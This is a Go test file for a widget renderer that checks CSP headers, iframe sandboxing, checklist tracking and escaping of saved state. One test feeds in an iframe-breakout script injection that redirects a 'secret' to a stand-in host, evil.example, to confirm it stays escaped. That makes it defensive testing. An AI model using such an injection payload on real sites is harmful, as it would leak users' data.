package magicink

import (
	"html"
	"strings"
	"testing"
)

func TestRenderWidgetsAndCSP(t *testing.T) {
	doc := RenderWidget("magic-checklist", "```json\n{\"items\":[{\"text\":\"Ship Koto\",\"checked\":false}]}\n```", true, "")
	if !strings.Contains(doc, "default-src 'none'") {
		t.Fatal("missing strict CSP meta tag")
	}
	if !strings.Contains(doc, "Ship Koto") || !strings.Contains(doc, "#211f1c") {
		t.Fatalf("expected dark checklist document, got:\n%s", doc)
	}

	tbl := RenderWidget("magic-table", `{"columns":["Item","Cost"],"rows":[["API","$5"]]}`, false, "")
	if !strings.Contains(tbl, "Interactive Table") || !strings.Contains(tbl, "#fcfbf9") {
		t.Fatalf("expected light table document, got:\n%s", tbl)
	}
}

func TestChecklistTracksDuplicateTasksById(t *testing.T) {
	doc := html.UnescapeString(RenderWidget("magic-checklist",
		`{"items":[{"text":"Review","checked":false},{"text":"Review","checked":false}]}`, false, ""))
	if !strings.Contains(doc, "ticked.includes(idx)") || strings.Contains(doc, ".map(it => it.text)") {
		t.Fatalf("checklist still tracks rows by text:\n%s", doc)
	}
}

func TestWidgetStaysInSandbox(t *testing.T) {
	const fragment = `"></iframe><script>location = "https://evil.example/?d=secret"</script>`
	doc := RenderWidget("magic-widget", fragment, false, "")
	if !strings.Contains(doc, `<iframe sandbox="allow-scripts" `) {
		t.Fatal("widget is not in a sandboxed iframe that only allows scripts")
	}
	if strings.Count(doc, "<script") != 1 || strings.Count(doc, "</iframe>") != 1 {
		t.Fatalf("widget markup escaped the iframe:\n%s", doc)
	}
	if !strings.Contains(doc, html.EscapeString(fragment)) {
		t.Fatal("widget markup is missing")
	}
	if strings.Count(doc, "form-action") != 2 || strings.Count(doc, "base-uri") != 2 {
		t.Fatal("expected the full CSP on both the page and the widget")
	}
}

func TestWidgetGetsItsStateBack(t *testing.T) {
	doc := html.UnescapeString(RenderWidget("magic-widget", "<b>hi</b>", false, `{"n":"</script><b>1"}`))
	if !strings.Contains(doc, `{"n":"\u003c/script\u003e\u003cb\u003e1"}`) {
		t.Fatalf("state is missing or not escaped:\n%s", doc)
	}
	for _, bad := range []string{"", "alert(1)", "null", `{"n":1}`} {
		if doc := html.UnescapeString(RenderWidget("magic-widget", "<b>hi</b>", false, bad)); !strings.Contains(doc, "Object.entries({})") {
			t.Errorf("state %q got into the page", bad)
		}
	}
}
